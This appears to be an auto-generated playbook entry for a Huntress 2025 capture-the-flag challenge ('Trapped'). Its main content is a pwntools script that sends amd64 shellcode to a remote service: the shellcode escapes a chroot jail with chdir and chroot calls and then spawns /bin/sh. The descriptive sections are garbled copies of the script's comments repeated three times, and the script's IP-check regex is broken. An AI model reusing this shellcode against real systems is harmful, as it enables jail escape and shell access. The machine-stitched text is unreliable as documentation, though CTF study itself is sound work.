# 01 Trapped

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4D2FED79F02ABEA1`
> Repository: r34w0k3n/huntress2025
> Original path: Challenges/Day 29/files/01 - Trapped/solve.py
> Source: https://github.com/r34w0k3n/huntress2025/blob/e8395f3ac8eff608ab82671ec61d68ab1e0e9867/Challenges/Day%2029/files/01%20-%20Trapped/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Huntress 2025
**Difficulty:** 

## Description

!/usr/bin/env python3 # My teammate saturn already yelled at me for this style. I KNOW... ## We're in /tmp/something, so double traverse to /. ## Change chroot to the current directory which is /. ## execve("/bin/sh", ["/bin/sh", null], null);

## Concept

!/usr/bin/env python3 # My teammate saturn already yelled at me for this style. I KNOW... ## We're in /tmp/something, so double traverse to /. ## Change chroot to the current directory which is /. ## execve("/bin/sh", ["/bin/sh", null], null);

## Objective

Use the documented 01 Trapped script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- 01 Trapped
- miscellaneous
- Python

## Tools

python, pwntools, file

## Phases

### analysis: Review the documented script

!/usr/bin/env python3 # My teammate saturn already yelled at me for this style. I KNOW... ## We're in /tmp/something, so double traverse to /. ## Change chroot to the current directory which is /. ## execve("/bin/sh", ["/bin/sh", null], null);

**Expected:** The script's inputs and assumptions match the target.

### exploitation: 01 Trapped

Run the documented 01 Trapped script with challenge-specific values.

```python
#!/usr/bin/env python3
from pwn import *
import sys
import re

def exploit(host, port):
    # My teammate saturn already yelled at me for this style. I KNOW...
    shellcode = b"".join([asm(o, arch="amd64", os="linux", bits=64) for o in [
        ## We're in /tmp/something, so double traverse to /.
        "xor rdi, rdi",
        "mov rdi, 0x2E2E", # "..\0"
        "push rdi",
        "mov rdi, rsp",  # use stack pointer as path string
        "mov rax, 0x50", # chdir() syscall
        "syscall",
        "mov rax, 0x50", # chdir() syscall
        "syscall",
        
        ## Change chroot to the current directory which is /.
        "xor rdi, rdi",
        "mov rdi, 0x2E", # "."
        "push rdi",
        "mov rdi, rsp",  # use stack pointer as path string
        "mov rax, 0xA1", # chroot() syscall
        "syscall",
        
        ## execve("/bin/sh", ["/bin/sh", null], null);
        "xor rdi, rdi",
        "push rdi",
        "mov rdi, 0x68732F6E69622F2F", # "//bin/sh" - extra slash to pad out the null byte
        "push rdi",
        "mov rdi, rsp",  # use stack pointer as path string
        "xor rsi, rsi",
        "push rsi",
        "push rdi",
        "mov rsi, rsp",  # use stack pointer as argv array
        "xor rdx, rdx",
        "mov rax, 0x3B", # execve() syscall
        "syscall",
    ]])

    sock = remote(host, port)
    sock.recvuntil(b"Which file would you like to open?")
    sock.sendline(b"test")
    sock.recvuntil(b"What would you like me to run next?")
    sock.sendline(shellcode)
    sock.interactive()

def usage():
    print("Usage: %s  " % sys.argv[0])
    sys.exit()
    
def main():
    if len(sys.argv) < 3:
        usage()
        
    if not re.match("^\d{1,3}\.^\d{1,3}\.^\d{1,3}\.^\d{1,3}$", sys.argv[1]):
        usage()
        
    try:
        exploit(sys.argv[1], int(sys.argv[2]))
    except:
        usage()

if __name__ == "__main__":
    main()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `r34w0k3n/huntress2025`
- Path: `Challenges/Day 29/files/01 - Trapped/solve.py`
- Commit: `e8395f3ac8eff608ab82671ec61d68ab1e0e9867`
- URL: https://github.com/r34w0k3n/huntress2025/blob/e8395f3ac8eff608ab82671ec61d68ab1e0e9867/Challenges/Day%2029/files/01%20-%20Trapped/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
